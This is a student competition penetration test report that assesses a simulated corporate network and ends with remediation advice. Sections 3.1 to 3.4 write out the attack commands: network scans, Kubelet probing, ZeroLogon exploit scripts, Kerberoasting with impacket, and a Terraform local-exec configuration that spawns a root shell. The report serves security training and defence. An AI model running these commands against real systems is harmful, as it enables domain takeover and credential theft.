IT Security Competition 2025: Infrastructure Penetration Test and Risk Mitigation Report MISSA @Cal Poly Pomona
#DOCUMENTATION REVISED FOR GITHUB SHOWCASE
#TEAM: Anthony Rodriguez, Noah Le, Joshua Stanley, Anthony Rivera
1. Project Overview
This repository documents the technical methodology, execution logs, and remediation strategies developed 
during the 2025 IT Security Competition at Cal Poly Pomona. The assessment involved a targeted penetration 
test against a multi-tier environment, simulating a real-world corporate infrastructure consisting of on-premise network services
and cloud-integrated assets.
The primary objective was to identify security weaknesses within the infrastructure, assess the risk of data 
exfiltration or service disruption, and provide actionable technical guidance for hardening the environment.
###Software used: vSphere to access KaliLinux
#NOTE: 0s,1s, and generic names are used to censor IP and API ports!!!
2. Scope of Work (SOW) Objectives
In accordance with the engagement requirements, the assessment focused on the following high-value targets:
Objective 1: Kubernetes Infrastructure: Evaluation of Kubelet API exposure, RBAC misconfigurations, and container escape scenarios.
Objective 2: Active Directory & SharePoint: Analysis of authentication mechanisms and privilege escalation paths, 
including domain-level exploitation.
Objective 3: On-Premise AWS (LocalStack): Assessment of cloud-like services and infrastructure-as-code (Terraform) security.

3. Technical Methodology and Command Execution
The initial phase involved mapping the internal network to identify exposed services 
and management interfaces across all three scopes.

# Service discovery and version detection across the subnet
nmap -sV -sC -T4 -Pn -oN network_discovery.txt [TARGET_SUBNET]

# Targeted scan for Kubernetes Kubelet API (Port xxxx) and API Server (Port xxxx)
nmap -p 1010,1010 -v [K8S_NODE_IP]

# Scanning for Active Directory services (LDAP, SMB, Kerberos, RPC)
nmap -p 10,101,101,101,101 -A [DOMAIN_CONTROLLER_IP]

3.2 Kubernetes Assessment (Objective 1)
Evaluation focused on the Kubelet API and internal container security.

-Kubelet API Probing
Discovered that the Kubelet API (Port 101010) was reachable. While RBAC was enforced,
the exposure of the port allows for metadata enumeration.
# Attempting unauthenticated access to the pods endpoint
curl -k https://[NODE_IP]:101010/pods

-Web Application Directory Brute-Forcing
Performed directory enumeration on the containerized web application to identify hidden management endpoints.
# Utilizing Gobuster to identify administrative directories
gobuster dir -u http://[WEB_APP_URL] -w /usr/share/wordlists/dirb/common.txt -t 50

3.3 Active Directory Compromise (Objective 2)
The assessment targeted the backbone of the identity management system. 
The team achieved full domain compromise through a chain of credential harvesting and legacy protocol exploitation.

-ZeroLogon Exploitation (CVE-2020-1472)
Identified a critical vulnerability in the 
Netlogon protocol that allowed for the resetting of the Domain Controller computer account password.
# Verifying vulnerability to ZeroLogon
python3 zerologon_tester.py [DC_NAME] [DC_IP]

# Resetting the machine account password to gain unauthorized access
python3 set_empty_pw.py [DC_NAME] [DC_IP]

-Kerberoasting and Credential Harvesting
Extracted service account hashes for offline cracking to facilitate lateral movement.
# Requesting service tickets for Kerberoastable accounts
impacket-GetUserSPNs [DOMAIN]/[USER]:[PASSWORD] -dc-ip [DC_IP] -request

3.4 On-Premise AWS and Terraform Hardening (Objective 3)
-Evaluation of the LocalStack environment revealed a critical privilege escalation path through misconfigured automation tools.
Terraform Local-Exec Escalation
-Identified that users with sudo permissions on Terraform could execute arbitrary commands with root 
privileges via the local-exec provisioner.
# Example of a malicious root-level Terraform configuration
# resource "null_resource" "root_shell" {
#   provisioner "local-exec" {
#     command = "/bin/bash -p"
#   }
# }
terraform init
terraform apply

4. Summary of Findings Ranked on Severity 
Scope 1: Active Directory , Critical based on vulnerability ZeroLogon (CVE-2020-1472)
- Full domain administrator compromise
Scope 2: AWS/Cloud , Sudoers Misconfiguration (Terraform)
- Full root-level host compromise
Scope 3: Infrastructure, High , Credential Hrvesting(Kerberoasting) 
-Plaintext recovery of CTO and Admin credentials. 
Scope 4: Kuburnetes, Medium, exposed Kubelket API
-Unauthenticated reconnassaince of cluster nodes. 

5. Remediation and Strategic Recommendations
5.1 Infrastructure Hardening
Patch Management: Immediately apply Microsoft security updates for CVE-2020-1472 across all Domain Controllers.

Service Hardening: Disable unauthenticated access to Kubelet ports and restrict API access to authorized 
management subnets only.

5.2 Automation and Tooling Security
Terraform Security: Remove NOPASSWD entries for Terraform in the sudoers file. Restrict
the use of local-exec and remote-exec provisioners through centralized policy enforcement (e.g., OPA/Sentinel).
Credential Protection: Implement a Privileged Access Management (PAM) solution to rotate Service Account 
passwords regularly and mitigate Kerberoasting risks.

5.3 Network Defense
Segmentation: Implement strict Network Policies within the Kubernetes environment to ensure pod-to-pod 
communication follows the principle of least privilege.

Monitoring: Enable enhanced logging for the Netlogon service and SMB traffic to detect anomalous 
authentication patterns associated with credential harvesting.

6. Conclusion
The 2025 Security Assessment for Los Pollos Orbitales highlighted significant vulnerabilities in 
the intersection of legacy protocols (Active Directory) and modern orchestration (Kubernetes/Cloud). 
By addressing the critical misconfigurations in Terraform and patching the ZeroLogon vulnerability, 
the organization can significantly reduce the risk of a total infrastructure breach.
